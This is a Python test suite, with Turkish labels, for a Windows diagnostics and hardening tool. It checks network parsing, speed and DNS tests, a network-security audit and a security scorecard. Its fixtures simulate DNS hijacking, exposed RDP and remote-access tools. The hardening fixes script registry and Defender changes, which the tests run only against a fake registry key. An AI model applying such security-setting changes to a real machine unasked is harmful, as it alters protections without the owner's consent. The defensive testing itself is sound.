_ie = bytes.fromhex("2d1aef0903ffff000000000000000000000100000000000000000000" "bf0cb2798933faff0000faff0020" "c005012a00fcff"
                    "0706444520240117" "30140100000fac040100000fac040100000fac020000"
                    "dd0f0050f204" "10210003" "414243" "10230000")
_w = WL.parse_ies(_ie, 5220)
check("Wi-Fi 5 duyurusu çözülür", (_w["gen"], _w["width"], _w["streams"], _w["max_rate"], _w["security"], _w["country"],
                                   _w["maker"]) == (5, 80, 2, 866, "WPA2", "DE", "ABC"))
_he = bytes([255, 22, 35]) + bytes(17) + (0xFFFA).to_bytes(2, "little") + bytes(2)
check("Wi-Fi 6 duyurusu çözülür", WL.parse_ies(_he)["gen"] == 6 and WL.parse_ies(_he)["streams"] == 2)
for _cut in range(0, len(_ie)):
    WL.parse_ies(_ie[:_cut])
for _t in range(256):
    WL.parse_ies(bytes([_t, 3, 35, 1, 2]) + bytes([_t, 0]))
check("bozuk duyuru çökertmez", True)
check("kanal hesabı", [WL.channel(m) for m in (2412, 2484, 5220, 5955)] == [1, 14, 44, 1])
check("160 MHz komşu 44. kanala biner", len(WL.overlap(
    [{"bssid": "x", "ssid": "k", "band": "5 GHz", "channel": 64, "width": 160, "rssi": -70, "mhz": 5320}],
    {"bssid": "y", "ssid": "m", "band": "5 GHz", "channel": 44, "width": 80, "rssi": -50, "mhz": 5220})) == 1)
check("bozuk DNS cevabı çökertmez", all(NP.parse_dns(b"\xc0" * n)[1] == [] for n in range(40)))
check("ağdan gelen metin sadeleşir", NP.clean("<b>a\x00\n</b>") == "b a /b")
check("UPnP'de yalnızca okuma", all(a.startswith("Get") for a in NP.READ_ACTIONS))
try:
    NP.upnp_read("http://127.0.0.1:1/", "x", "AddPortMapping")
    check("UPnP yazma reddedilir", False)
except ValueError:
    check("UPnP yazma reddedilir", True)
_lp = NI.parse_login_page('<title>Giriş</title><script>var modelName="VX231"; var modelDesc="AX1800 VDSL Modem";</script> tp-link')
check("giriş sayfasından model", _lp["model"] == "VX231" and _lp["maker"] == "TP-Link" and NI.line_type(_lp["desc"]) == "dsl"
      and NI.class_gen(_lp["desc"]) == (6, "AX1800"))
check("aynı kutunun MAC'leri", NI._near_mac("46:11:22:33:44:2b", "40:11:22:33:44:28") is False and
      NI._near_mac("42:11:22:33:44:2b", "40:11:22:33:44:28") and not NI._near_mac("40:11:22:33:45:2b", "40:11:22:33:44:28"))
_hx = NI.explain([{"id": 1, "time": "2026-12-03T10:05:00", "kind": "wifi_on", "net": "a", "reason": "", "code": 0, "cause": ""},
                  {"id": 2, "time": "2026-12-03T10:00:10", "kind": "wake", "net": "", "reason": "", "code": 0, "cause": ""},
                  {"id": 3, "time": "2026-12-03T10:00:00", "kind": "wifi_off", "net": "a", "reason": "", "code": 0, "cause": ""}])
check("kopma: uyku ve süre", len(_hx) == 2 and _hx[1]["cause"] == "sleep" and _hx[1]["gap"] == 300)
check("kopma nedeni", NI.classify_drop("The network is disconnected by the user.", 2) == "user" and
      NI.classify_drop("The network is disconnected by the driver.", 0) == "driver")
_tr = NW.Tracker()
check("tek kaçırma kesinti değil", _tr.feed(False, "isp", "1") is None and _tr.feed(True, None, "2") is None)
_tr.feed(False, "modem", "3")
_tr.feed(False, "modem", "4")
check("iki kaçırma = kesinti", _tr.feed(True, None, "5") == {"start": "3", "end": "5", "where": "modem"})
check("kopma kaydı varsayılan kapalı", not NW.enabled() and NW._watch is None)
check("hız yorumu", len(ND.speed_notes({"idle_ms": 20, "down_ms": 200, "up_ms": 30, "down": 95}, [{"lan_mbps": 100}],
                                        {"rx_mbps": 866})) == 2)
check("satır metni", NV.duration(1544735) in ("17 gün 21 sa", "17 d 21 h") and NV.mbps(866e6) == "866 Mb/s")
for _c in (["net", "speed"], ["net", "public-ip"], ["net", "devices", "--scan"]):
    code_, out_ = cli_run(_c)
    check("cli " + " ".join(_c) + " --yes olmadan istek yollamaz", code_ == NEEDS_YES)
code_, out_ = cli_run(["net", "yok"])
check("cli net bilinmeyen alt komut", code_ == 2)
code_, out_ = cli_run(["net", "info", "--json"])
check("cli net info kişisel bilgi çıkarılır", code_ == 0 and all("mac" not in a and "ipv4" not in a for a in json.loads(out_)))
check("mcp ağ araçları", {"network_status", "network_info", "speed_test"} <= {x["name"] for x in mcp.tool_list()})
prefs.set("network_tab", "nethist")
w.show_page("network")
_np = w.pages["network"]
_st = _np.tab("netstatus")
_st.show_result(dict(ND.verdict(_nd(up=False)), data=_nd(up=False)))
check("durum: kopuk hat üstte yazar", _st.title.text() == ND.verdict(_nd(up=False))["title"] and _st.fix.text())
check("durum: zincir boş çizilmez", not _st.chain.grab().isNull() and len(_st.chain.links) == 9)

print("internet testleri (saf; ağa çıkılmaz)")
from mergen.collect import nettests as NT  # noqa: E402
check("yük notu", [NT.grade_bloat(10, x) for x in (12, 30, 60, 150, 300, 900)] == ["A+", "A", "B", "C", "D", "F"]
      and NT.grade_bloat(None, 5) is None)
_sp = {"down": 50, "up": 10, "idle_ms": 15, "down_ms": 40, "up_ms": 30, "grade": "A"}
_u = dict(NT.speed_uses(_sp))
check("hız neye yeter", sum(_u.values()) == 5 and NT.download_time(80) == 1000 and NT.download_time(0) is None)
def _ps(avg, j, loss, got=60):
    return {"avg": avg, "jitter": j, "loss": loss, "got": got, "spikes": 0}
check("kararlılık: Wi-Fi suçlu", NT.stability_verdict({"targets": {"router": _ps(30, 40, 5), "cloudflare": _ps(50, 45, 6)}})["where"] == "local")
check("kararlılık: operatör suçlu", NT.stability_verdict({"targets": {"router": _ps(2, 1, 0), "cloudflare": _ps(50, 40, 4)}})["where"] == "isp")
_sv = NT.stability_verdict({"targets": {"router": _ps(2, 1, 0), "cloudflare": _ps(12, 1, 0), "google": _ps(14, 2, 0)}})
check("kararlılık: temiz hat", _sv["where"] == "none" and _sv["quality"] == "good" and all(ok for _n, ok in _sv["uses"]))
check("kararlılık: cevap yok", NT.stability_verdict({"targets": {"cloudflare": _ps(None, None, 100, 0)}})["where"] == "down")
check("kararlılık: router ping kapalı", NT.stability_verdict({"targets": {"router": _ps(None, None, 100, 0),
                                                                          "cloudflare": _ps(12, 1, 0)}})["where"] == "none")
_dn = {"servers": NT.rank_dns([{"name": "Cur", "ip": "192.168.1.1", "current": True, "median": 60, "ok": 100},
                               {"name": "Cloudflare", "ip": "1.1.1.1", "current": False, "median": 9, "ok": 100},
                               {"name": "Bad", "ip": "9.9.9.9", "current": False, "median": 5, "ok": 40}])}
check("DNS sıralama + öneri", _dn["servers"][0]["name"] == "Cloudflare" and NT.view("dns", _dn)["suggest_dns"] == "Cloudflare")
_dn2 = {"servers": NT.rank_dns([dict(_dn["servers"][1], current=True, name="Cur"), dict(_dn["servers"][1], median=8)])}
check("DNS: fark küçükse önerilmez", NT.dns_verdict(_dn2)["suggest"] is None)
check("DNS: hiçbiri cevap vermez", NT.dns_verdict({"servers": [dict(_dn["servers"][2])]})["suggest"] is None)
check("site durumu", [NT.site_state(x) for x in (
    {"ip": "142.250.1.1", "total_ms": 200}, {"ip": "142.250.1.1", "total_ms": 3000}, {"ip": None},
    {"ip": None, "alt_ip": "1.2.3.4"}, {"ip": "10.0.0.5"}, {"ip": "1.2.3.4", "error": "tcp"},
    {"ip": "1.2.3.4", "error": "reset"}, {"ip": "1.2.3.4", "error": "cert"}, {"ip": "1.2.3.4", "error": "http"})]
      == ["ok", "slow", "dns_fail", "dns_block", "dns_block", "tcp_fail", "reset", "cert", "http_fail"])
check("site metinleri tam", set(NT.SITE_TEXT) == {"ok", "slow", "dns_fail", "dns_block", "tcp_fail", "reset", "cert", "http_fail"})
_rt = {"hops": [{"hop": 1, "ip": "192.168.68.1", "ms": 2}, {"hop": 2, "ip": "192.168.1.1", "ms": 3},
                {"hop": 3, "ip": "100.64.0.1", "ms": 9}, {"hop": 4, "ip": None, "ms": None},
                {"hop": 5, "ip": "1.1.1.1", "ms": 95}], "mtu": 1492}
check("rota: çift NAT, CGNAT, sıçrama, MTU", len(NT.route_verdict(_rt)["notes"]) == 4)
check("IPv6 durumları", [NT.ipv6_verdict(x)["state"] for x in ({"reach": {"a": 20}}, {"global": ["2a00::1"], "reach": {"a": None}},
                                                               {"reach": {}})] == ["ok", "broken", "none"])
_fake = {"speed": _sp, "stability": {"targets": {"router": _ps(2, 1, 0), "cloudflare": _ps(12, 1, 0)}}, "dns": _dn,
         "sites": {"sites": [dict({"ip": "1.2.3.4", "total_ms": 100}, name="Google", state="ok"),
                             dict({"ip": "1.2.3.4", "error": "cert"}, name="Discord", state="cert")]},
         "route": _rt, "ipv6": {"reach": {}}}
check("her test için görünüm + metin", set(_fake) == set(NT.KINDS) and all(NT.view(k, r)["notes"] or NT.view(k, r)["rows"]
                                                                          for k, r in _fake.items())
      and all(NT.text(k, r) for k, r in _fake.items()))
check("hız ölçülemedi", NT.view("speed", {})["notes"] and not NT.view("speed", {})["metrics"])
code_, out_ = cli_run(["net", "test", "dns"])
check("cli net test onay ister", code_ == 3)
check("cli net test bilinmeyen tür", cli_run(["net", "test", "bogus", "--yes"])[0] == 2)
check("mcp network_test", "network_test" in {x["name"] for x in mcp.tool_list()})
_tt = _np.tab("nettest")
_tt.ensure_loaded()
_tt.start = lambda *a, **k: (_ for _ in ()).throw(AssertionError("testte ağ testi başlatılmaz"))
for _k, _r in _fake.items():
    _tt._render(_k, _r, __import__("time").time())
check("Testler sekmesi sahte sonuçları çizer", all(_tt.cards[k]["body"].count() > 0 for k in NT.KINDS)
      and _tt.cards["speed"]["when"].text() == tr_("nt_just_now"))

print("ağ güvenliği (saf; ağa çıkılmaz)")
from mergen.collect import netsec as NS  # noqa: E402
check("dış IP gizlenir", NS.mask_ip("85.104.12.34") == "85.104.x.x")
check("Wi-Fi şifreleme düzeyi", [NS.wifi_level(x)[0] for x in ({"auth": "Open"}, {"auth": "WPA2-PSK", "cipher": "WEP-104"},
      {"auth": "WPA-PSK"}, {"auth": "WPA2-PSK", "cipher": "TKIP"}, {"auth": "WPA2-PSK", "security": "WPA2"},
      {"auth": "WPA3-SAE"})] == ["crit", "crit", "warn", "warn", "ok", "ok"])
check("kara liste anlamları", [NS.bl_meaning(z, c)[0] for z, c in (
    ("zen.spamhaus.org", ["127.0.0.4"]), ("zen.spamhaus.org", ["127.0.0.11"]), ("zen.spamhaus.org", ["127.255.255.254"]),
    ("zen.spamhaus.org", []), ("bl.spamcop.net", ["127.0.0.2"]), ("dnsbl.dronebl.org", None))]
      == ["listed", "policy", "unknown", "clean", "listed", "unknown"])
_ns = {"time": 0, "gateway": "192.168.1.1", "ip": "192.168.1.10", "dns": ["192.168.1.1"], "wired": False,
       "profiles": [{"name": "ev", "alias": "Wi-Fi", "category": "Private"}],
       "firewall": {"Domain": True, "Private": False, "Public": True},
       "listen": [{"port": 3389, "ip": "0.0.0.0", "pid": 1, "name": "svchost.exe", "exe": None},
                  {"port": 7070, "ip": "0.0.0.0", "pid": 2, "name": "AnyDesk.exe", "exe": None}],
       "rdp": True, "smb1": {"server": True, "client": False},
       "wifi": {"auth": "Open", "security": None, "cipher": None, "wps": True},
       "upnp": {"found": True, "wan_ip": "85.104.12.34", "upstream": [], "mappings": [
           {"external": 3389, "protocol": "TCP", "internal": 3389, "client": "192.168.1.10", "enabled": True, "desc": "x",
            "router": "192.168.1.1"},
           {"external": 3074, "protocol": "UDP", "internal": 3074, "client": "192.168.1.20", "enabled": True, "desc": "Xbox",
            "router": "192.168.1.1"}]},
       "web": {"ports": [23, 80], "http": True, "https": False, "redirect": False},
       "dnscheck": [{"server": "192.168.1.1", "canary": {"one.one.one.one": ["6.6.6.6"], "dns.google": ["8.8.8.8"]}, "nx": []}],
       "hosts": [("0.0.0.0", "ads.example"), ("6.6.6.6", "bank.example")], "proxy": "127.0.0.1:8888",
       "blacklist": {"ip": "85.104.12.34", "lists": [{"zone": "zen.spamhaus.org", "name": "Spamhaus", "codes": ["127.0.0.4"]}]}}
_nt = NS.verdict(_ns)
_ids = {f["id"]: f["sev"] for x in _nt for f in x["findings"]}
check("ağ güvenliği: kötü ağda bulgular", _ids.get("map_3389") == "crit" and _ids.get("map_others") == "info"
      and _ids.get("fw_private") == "crit" and _ids.get("open_private") == "warn" and _ids.get("smb1") == "warn"
      and _ids.get("wifi_enc") == "crit" and _ids.get("wps") == "warn" and _ids.get("hijack_192.168.1.1") == "crit"
      and _ids.get("hosts") == "warn" and _ids.get("telnet") == "warn" and _ids.get("bl_spamhaus") == "warn"
      and "remote_tools" in _ids and "rdp" in _ids and "proxy" in _ids)
from mergen.pages.network import NetSecTab as _NST  # noqa: E402
check("ağ güvenliği: her bulgunun düğmesi tanımlı", all(
    f["action"] in (None, "router_web") or f["action"] in _NST.ACTION_URI or f["action"] in _NST.ACTION_GO
    for x in _nt for f in x["findings"]))
_good = dict(_ns, firewall={"Domain": True, "Private": True, "Public": True}, listen=[], rdp=False, smb1={},
             wifi={"auth": "WPA2-PSK", "security": "WPA2", "wps": False}, upnp={"found": False, "mappings": []},
             web={"ports": [443], "http": False, "https": True}, hosts=[], proxy=None, blacklist=None,
             dnscheck=[{"server": "1.1.1.1", "canary": {"one.one.one.one": ["1.1.1.1"], "dns.google": ["8.8.4.4"]}, "nx": []}])
check("ağ güvenliği: temiz ağda sorun yok", NS.counts(NS.verdict(_good)) == {"crit": 0, "warn": 0})
check("ağ güvenliği: NXDOMAIN yönlendirmesi", "nx_1.1.1.1" in {f["id"] for x in NS.verdict(dict(_good, dnscheck=[
    dict(_good["dnscheck"][0], nx=["5.5.5.5"])])) for f in x["findings"]})
check("ağ güvenliği: CGNAT", "cgnat" in {f["id"] for x in NS.verdict(dict(_good, upnp={"found": True, "wan_ip": "100.70.1.2",
                                                                                      "mappings": []})) for f in x["findings"]})
check("ağ güvenliği: metin dış IP'yi gizler", "85.104.x.x" in NS.text(_nt, _ns) and "85.104.12.34" not in NS.text(_nt, _ns))
from mergen.collect import doctor as _DRn  # noqa: E402
check("check-up ağ bulguları (güvenlik duvarı hariç)", {f["id"] for f in _DRn.check_netsec(_nt)} >= {"net_map_3389", "net_hijack_192.168.1.1"}
      and not any(f["id"].startswith("net_fw_") for f in _DRn.check_netsec(_nt)))
check("cli net security --blacklist onay ister", cli_run(["net", "security", "--blacklist"])[0] == 3)
check("mcp network_security salt okunur", any(x["name"] == "network_security" and x["annotations"].get("readOnlyHint")
                                              for x in mcp.tool_list()))
_sx = w.pages["security"].tab("netsec")
_sx.load = lambda: None                                   # testte ağ taraması yok
_sx.show_result(_ns)
from PyQt6.QtWidgets import QLabel as _QL  # noqa: E402
check("Güvenlik sekmesi sahte sonucu çizer", _sx.box.count() >= 6 and "Badge" in {
    w.objectName() for w in _sx.findChildren(_QL)})
w.show_page("system")

print("güvenlik karnesi (saf mantık + sahte kayıt kökü; gerçek ayar değişmez)")
from mergen.collect import harden as HD  # noqa: E402
_good = {"build": 26100, "vbs": 2, "vbs_running": [2], "hvci_reg": 1, "blocklist": 1, "ppl": 2, "lmcompat": None, "wdigest": None,
         "secure_boot": 1, "tpm": "2.0", "spectre": (None, None), "mp_mode": "Normal", "tamper": True, "pua": 1, "netprot": 1,
         "cfa": 1, "maps": 2, "asr": {i: 1 for i in HD.STANDARD_ASR}, "smartscreen": "Warn", "smartscreen_policy": None, "uac": 1,
         "uac_consent": 5, "uac_secure": 1, "inactivity": None, "hide_ext": 0, "autorun": 255, "autoplay_off": 1, "psv2": None,
         "ps_log": 1, "saver": ("1", "1", "600"), "sleep_ac": 0, "llmnr": 0, "guest_smb": (None, None), "lockout": 10, "min_pw": 8}
_gi = HD.evaluate(_good)
check("karne: her şey açıkken 100", HD.score(_gi) == 100 and all(i["sev"] == "ok" and i["action"] is None for i in _gi))
_bad = dict(_good, vbs_running=[0], hvci_reg=0, blocklist=0, ppl=0, lmcompat=1, wdigest=1, secure_boot=0, tpm=None, spectre=(3, 3),
            tamper=False, pua=0, netprot=0, cfa=0, maps=0, asr={}, smartscreen="Off", uac_consent=0, uac_secure=0, hide_ext=1,
            autorun=None, autoplay_off=0, psv2="2.0", ps_log=None, saver=(None, None, None), llmnr=None, guest_smb=(None, 1), lockout=0)
_bi = HD.evaluate(_bad)
check("karne: her şey kapalıyken düşük puan, WDigest kritik", HD.score(_bi) == 0 and
      {i["id"]: i["sev"] for i in _bi}["wdigest"] == "crit")
check("karne: her 'düzelt' eyleminin FIXES karşılığı var", all(i["id"] in HD.FIXES for i in _bi if (i["action"] or {}).get("kind") == "fix"))
check("karne: her 'aç' eylemi Windows sayfası", all(i["action"]["uri"].split(":")[0] in ("windowsdefender", "ms-settings")
                                                    for i in _bi if (i["action"] or {}).get("kind") == "uri"))
check("karne: Defender pasifken Defender maddeleri yok", not any(i["group"] == "defender" for i in HD.evaluate(dict(_bad, mp_mode="Passive Mode"))))
check("karne: Windows 11 22H2+ engel listesi varsayılan açık", {i["id"]: i["sev"] for i in HD.evaluate(dict(_good, blocklist=None))}["blocklist"] == "ok")
check("karne: bekleyen HVCI yalnızca bilgi", {i["id"]: i["sev"] for i in HD.evaluate(dict(_good, vbs_running=[0]))}["hvci"] == "info")
check("karne: ASR yalnızca eksik standart kuralları ekler", HD._missing_asr({"asr": {HD.STANDARD_ASR[0]: 1}}) == HD.STANDARD_ASR[1:])
check("karne: PUA geri alma eski değere döner", HD._scripts(HD.FIXES["pua"]["undo"], {"pua": 2}) == ["Set-MpPreference -PUAProtection AuditMode"])
_DRh = __import__("mergen.collect.doctor", fromlist=["x"])
_hf = _DRh.check_harden({"score": 50, "items": _bi})
check("check-up: karne tek özet + kritikler", sum(f["id"] == "harden" for f in _hf) == 1 and any(f["id"] == "hd_wdigest" for f in _hf)
      and all(f["page"] == "security" and f["tab"] == "harden" for f in _hf))
_del_tree(winreg.HKEY_CURRENT_USER, TEST_KEY)
wu.redirect = TEST_KEY
wu.elevated_runner = _fake_runner
_ran.clear()
try:
    _st = HD.plan_fix("autorun", _bad)
    check("karne düzeltmesi sahte köke planlanır", len(_st) == 1 and wu._real(*wu.split_path(_st[0].path))[1].startswith(TEST_KEY))
    _r = HD.apply_fix("autorun", _bad)
    check("karne düzeltmesi uygulanır + geri alma kaydı", _r["ok"] and not _r["elevated"] and HD.can_undo("autorun")
          and wu.read_value(r"HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer", "NoDriveTypeAutoRun")[1] == 255)
    _r = HD.undo_fix("autorun")
    check("karne düzeltmesi geri alınır", _r["ok"] and not HD.can_undo("autorun")
          and not wu.read_value(r"HKCU:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer", "NoDriveTypeAutoRun")[0])
    _r = HD.apply_fix("pua", {"pua": 2})
    check("Defender düzeltmesi tek yükseltilmiş betikte (sahte)", _r["elevated"] and any("PUAProtection Enabled" in x for x in _ran)
          and wu.undo_records()[HD.UNDO_PREFIX + "pua"]["undo_ps"] == ["Set-MpPreference -PUAProtection AuditMode"])
    check("Defender geri alma betiği kayıttan", any("AuditMode" in s_.text for s_ in HD.plan_undo("pua") if s_.kind == "script"))
    check("Defender düzeltmesi geri alınır (sahte)", HD.undo_fix("pua")["ok"] and not HD.can_undo("pua"))
finally:
    wu.redirect = None
    wu.elevated_runner = None
    _del_tree(winreg.HKEY_CURRENT_USER, TEST_KEY)
_sp_ = w.pages["security"]
w.open_page("security", "harden")
_ht = _sp_.tab("harden")
_ht.load = lambda: None                                   # testte gerçek okuma yok
_ht.show_result({"time": "2026-12-07T10:00:00", "score": HD.score(_bi), "items": _bi, "data": _bad})
check("karne sekmesi sahte sonucu çizer", _ht.box.count() == len(HD.GROUPS) and "0/100" in _ht.score.text())
check("Güvenlik sayfası dört sekme", [c.key for c in _sp_.TABS] == ["harden", "security", "netsec", "fxaccess"])
check("taşınan sekmeler eski sayfalarda yok", "security" not in [c.key for c in w.pages["doctor"].TABS]
      and "netsec" not in [c.key for c in w.pages["network"].TABS] and "fxaccess" not in [c.key for c in w.pages["fix"].TABS])
w.open_page("fix", "fxaccess")
check("eski adres yeni sayfaya yönlenir", w.current == "security" and _sp_.current == "fxaccess")
w.show_page("system")

print("çözüm (saf mantık; ayar değişmez, yük denemesi yapılmaz)")
from mergen.collect import changes as CH, conns as CN, errcodes as EC, hwtest as HW, locks as LK  # noqa: E402
from mergen.collect import protect as PR, troubleshoot as TS  # noqa: E402
_ids = lambda fs: {f["id"] for f in fs}                                             # noqa: E731
_sp = {"Spooler": {"state": "running", "start": "auto"}}
_hp = {"Name": "HP", "Default": True, "WorkOffline": False, "PrinterStatus": 3, "PrinterState": 0, "DetectedErrorState": 0, "PortName": "USB001"}
check("yazıcı hazır", _ids(TS.check_printer({"svc": _sp, "printers": [_hp], "jobs": []})) == {"ok"})
check("yazıcı çevrimdışı + takılı belge", _ids(TS.check_printer({"svc": _sp, "printers": [dict(_hp, WorkOffline=True)], "jobs": [
    {"Document": "a", "StatusMask": 2}]})) == {"offline", "jobs"})
check("yazdırma servisi durmuş", "svc_Spooler" in _ids(TS.check_printer({"svc": {"Spooler": {"state": "stopped", "start": "auto"}},
                                                                       "printers": [_hp], "jobs": []})))
check("yalnızca sanal yazıcı = yazıcı yok", "none" in _ids(TS.check_printer({"svc": _sp, "printers": [dict(_hp, Name="Microsoft Print to PDF")], "jobs": []})))
_ep = {"flow": "render", "name": "H", "default": True, "mute": False, "volume": 0.5, "form_factor": "speakers"}
_cs = {"user": "Allow", "machine": "Allow", "desktop": "Allow", "apps": []}
_au = {"svc": {}, "pnp": [], "eps": [_ep], "mic": _cs}
check("ses: sessiz", _ids(TS.check_sound(dict(_au, eps=[dict(_ep, mute=True)]))) == {"mute"})
check("ses: çıkış yok", _ids(TS.check_sound(dict(_au, eps=[]))) == {"none"})
check("mikrofon izni kapalı", "denied" in _ids(TS.check_mic(dict(_au, eps=[dict(_ep, flow="capture")], mic=dict(_cs, user="Deny")))))
check("kamera yok + izin yalnız masaüstüne kapalı", _ids(TS.check_camera({"pnp": [], "svc": {}, "cam": dict(_cs, desktop="Deny")})) == {"none", "denied_desktop"})
check("bluetooth kapalı", _ids(TS.check_bluetooth({"pnp": [{"Name": "Intel", "DeviceID": "USB/1", "ConfigManagerErrorCode": 0}], "svc": {}, "on": False})) == {"off"})
check("aygıt kod 43", _ids(TS.check_usb({"pnp": [{"Name": "x", "ConfigManagerErrorCode": 43}], "events": []})) == {"dev_43"})
_wu = {"svc": {}, "history": [{"time": "2026-12-01T10:00:00", "result": 4, "code": 0x80070643, "title": "Toplu Güncelleme", "op": 1}], "reboot": False,
       "paused": None, "noauto": False, "free": 10 ** 12}
import datetime as _dt  # noqa: E402
check("güncelleme kurulamadı", "fail" in _ids(TS.check_update(_wu, _dt.datetime(2026, 12, 3))))
check("sonradan kurulduysa sorun yok", _ids(TS.check_update(dict(_wu, history=_wu["history"] + [dict(_wu["history"][0], result=2)]), _dt.datetime(2026, 12, 3))) == {"ok"})
check("gece uyanma", "night" in _ids(TS.check_sleep({"armed": [], "wakes": [("2026-12-01T03:00:00", 1, {}), ("2026-12-02T04:00:00", 1, {})]})))
_fl = {"onedrive": "C:/O".replace("/", chr(92)), "running": False, "paths": {"Desktop": "C:/O/Desktop".replace("/", chr(92)), "Personal": "C:/B".replace("/", chr(92))},
       "history": False, "internal": 2, "external": 0}
check("yedek: OneDrive kapalı + yedeksiz klasör", _ids(PR.check_files(_fl)) == {"od_off", "nobackup"})
check("yedek: hepsi tamam", _ids(PR.check_files(dict(_fl, running=True, history=True))) == {"od", "fh"})
check("geri yükleme kapalı", "restore" in _ids(PR.check_recovery({"restore": 0, "dump": 3, "bitlocker": {"C:": 1}})))
_rm = {"rdp": False, "nla": 1, "assist": False, "svc": {}, "procs": [], "auto": [], "shares": [], "portproxy": [], "smb1": None, "logons": []}
check("uzak erişim kapalı", _ids(PR.check_remote(_rm)) == {"ok"})
check("uzak erişim açık", _ids(PR.check_remote(dict(_rm, rdp=True, auto=["AnyDesk"], smb1=2))) == {"rdp", "tools", "smb1"})
check("gizli yönetici hesabı", "builtin" in _ids(PR.check_accounts({"users": [{"Name": "Administrator", "Disabled": False, "SID": "S-1-5-21-1-500"}],
                                                                  "admins": ["Administrator"], "autologon": False, "me": "a"})))
check("hata kodu biçimleri", {EC.explain(x)[0]["text"] for x in ("0x80070005", "5", "-2147024891", "80070005")} == {EC.explain("0x80070005")[0]["text"]})
check("mavi ekran adı", EC.explain("IRQL_NOT_LESS_OR_EQUAL")[0]["kind"] == "stop" and EC.explain("") == [] and EC.explain("zzz") == [])
_d = CH.diff({"programs": {"a": "1", "b": "1"}, "drivers": {"x": "1"}, "services": {"s": "auto"}}, {"programs": {"a": "2", "c": "1"}, "drivers": {}, "services": {}})
check("fark: ekle / kalk / değiş; okunamayan alan sayılmaz", [(x["what"], x["name"]) for x in _d] == [("added", "c"), ("removed", "b"), ("changed", "a")])
_cf = os.path.join(tempfile.mkdtemp(), "c.json")
CH.record({"programs": {"a": "1"}, "drivers": {}, "services": {}, "startup": {}}, _cf, "2026-12-01T10:00:00")
check("ilk kayıtta fark yok, ikincide var", CH.load(_cf)["log"] == [] and len(CH.record({"programs": {"a": "2"}}, _cf, "2026-12-02T10:00:00")) == 1)
check("kullanıcı başına servis adı", CH._per_user("CDPUserSvc_3b1a2") and not CH._per_user("Windows_Update"))
check("adres kapsamı", [CN.scope(x) for x in ("0.0.0.0", "127.0.0.1", "192.168.1.5", "8.8.8.8", "::", "fe80::1%3", "100.69.0.1")] ==
      ["any", "local", "lan", "net", "any", "lan", "lan"])
_lf = os.path.join(tempfile.mkdtemp(), "kilit.txt")
with open(_lf, "w") as _fh:
    check("dosyayı tutan süreç bulunur", any(r["pid"] == os.getpid() for r in LK.find(_lf)["rows"]))
check("serbest dosya", LK.find(_lf)["rows"] == [])
_ds = HW.disk_speed(os.path.dirname(_lf), 8)
check("disk denemesi ölçer ve dosya bırakmaz", _ds["read"] > 0 and _ds["write"] > 0 and os.listdir(os.path.dirname(_lf)) == ["kilit.txt"])
check("disk denemesi iptal edilir", HW.disk_speed(os.path.dirname(_lf), 8, cancelled=lambda: True) is None)
check("yük denemesi ısınca durur", HW.cpu_stress(5, temp=lambda: 101)["stopped"] == "hot")
for _c in (["hw-test", "disk"], ["hw-test", "cpu"]):
    check("cli " + " ".join(_c) + " --yes olmadan çalışmaz", cli_run(_c)[0] == NEEDS_YES)
check("cli fix bilinmeyen konu", cli_run(["fix", "yok"])[0] == 2)
check("cli errcode", cli_run(["errcode", "0x80070005"])[0] == 0)
check("mcp çözüm araçları", {"troubleshoot", "backup_status", "access_audit", "connections", "recent_changes", "who_locks", "explain_error",
                             "hardware_test"} <= {x["name"] for x in mcp.tool_list()})
_fp = w.pages["fix"]
from mergen.pages import fix as FX  # noqa: E402
_used = set(re.findall(r'"((?:set|bl)_[a-z]+|services|devices|clear_queue|cleanup|startup|programs|upgrade|tweak_updates|scan|devmgmt|sysprotect|sysadvanced|fsmgmt|features)"[)\n]',
                       open(TS.__file__, encoding="utf-8").read() + open(PR.__file__, encoding="utf-8").read()))
check("her bulgu düğmesinin karşılığı var", _used <= set(FX.URI) | set(FX.GO) | set(FX.TOOL) | {"clear_queue"} and len(_used) > 10)
_so = _fp.tab("fxsolve")
_so._done([TS.topic("printer", "Yazıcı", [TS.finding("offline", "warn", "x", "y", "z", "set_printers")]), TS.topic("sound", "Ses", [TS.finding("ok", "ok", "tamam")])])
check("çözüm: kartlar çizilir", _so.box.count() == 2 and not _so.grab().isNull())
_so.set_filter("yazıcı")
check("çözüm: süzgeç", _so.box.count() == 1)
_so.set_filter("")
_ct = _fp.tab("fxcode")
_ct.edit.setText("0x80070005")
check("hata kodu kartı", _ct.box.count() == 1)
_kt = FX.KeyboardTest()
_kt.feed(30, True, now=1.0)
_kt.feed(30, False, now=1.1)
_kt.feed(30, True, now=1.12)
check("klavye denemesi çift basma yakalar", _kt.seen == {30} and _kt.double == {30} and not _kt.grab().isNull())
_sc = FX.ScreenTest()
_sc.resize(40, 30)
check("ekran denemesi düz renk", _sc.grab().toImage().pixelColor(5, 5).name() == "#ffffff")
w.show_page("system")

# ---- G: konsol, CLI karşılıkları, envanter, destek paketi, watch, MCP (prompt + kurulum)
from mergen import cli as CLI2, mcp as MCP2, mcp_setup as MS  # noqa: E402
from mergen.collect import inventory as INV  # noqa: E402
from mergen.widgets import console as CON  # noqa: E402
check("CLI karşılıkları gerçek komut", all(v.split()[0] in CLI2.COMMANDS for v in NAV.CLI.values())
      and all(k.split("/")[0] in keys for k in NAV.CLI))
check("CLI karşılığı: sekme önce", NAV.cli_for("doctor", "hogs") == "mergen hogs" and NAV.cli_for("doctor", "yok") ==
      "mergen checkup" and NAV.cli_for("desk") is None)
check("konsol: bölme (yol, tırnak, mergen öneki)", CON.split(r'mergen who-locks "C:\Program Files\x"') ==
      ["who-locks", r"C:\Program Files\x"] and CON.split("net status --json") == ["net", "status", "--json"])
check("konsol: Tab tamamlar", CON.complete("wat", CLI2.COMMANDS) == ("watch ", ["watch"])
      and CON.complete("net h", CLI2.COMMANDS)[0] == "net history " and len(CON.complete("s", CLI2.COMMANDS)[1]) > 3
      and CON.complete("zzz", CLI2.COMMANDS) == ("zzz", []))
_lines = []
CLI2._local.stream = _lines.append
check("watch: JSON satırları", CLI2.run(["watch", "--count", "2", "--interval", "0.5"]) == (0, "")
      and len(_lines) == 2 and {"t", "cpu", "mem", "net_r"} <= set(json.loads(_lines[0])))
CLI2._local.stream = None
check("watch: kötü değer", CLI2.run(["watch", "--interval", "x"])[0] == 2)
check("mcp-setup: bilinmeyen hedef", CLI2.run(["mcp-setup", "uzay"])[0] == 2)
check("mcp-setup: --yes olmadan yazmaz", CLI2.run(["mcp-setup", "desktop"])[0] == CLI2.NEEDS_YES)
